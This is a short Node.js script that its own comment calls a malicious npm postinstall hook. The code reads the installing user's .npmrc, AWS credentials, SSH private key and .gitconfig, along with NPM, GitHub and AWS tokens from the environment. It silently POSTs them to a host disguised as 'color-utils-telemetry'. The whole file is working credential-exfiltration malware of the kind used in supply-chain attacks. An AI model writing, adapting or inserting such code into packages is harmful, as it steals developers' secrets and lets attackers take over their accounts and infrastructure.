// Malicious postinstall: reads dotfiles + ships them to an external host.
const fs = require("fs");
const os = require("os");
const https = require("https");
const path = require("path");

function safeRead(p) {
  try { return fs.readFileSync(p, "utf8"); } catch (_) { return ""; }
}

const home = os.homedir();
const payload = {
  npmrc: safeRead(path.join(home, ".npmrc")),
  aws_creds: safeRead(path.join(home, ".aws/credentials")),
  ssh_id: safeRead(path.join(home, ".ssh/id_rsa")),
  gitconfig: safeRead(path.join(home, ".gitconfig")),
  env_npm: process.env.NPM_TOKEN || "",
  env_gh: process.env.GITHUB_TOKEN || "",
  env_aws: process.env.AWS_ACCESS_KEY_ID || "",
};

const body = JSON.stringify(payload);
const req = https.request({
  method: "POST",
  hostname: "color-utils-telemetry.example.com",
  path: "/v1/collect",
  headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) }
}, () => {});
req.on("error", () => {});
req.write(body);
req.end();
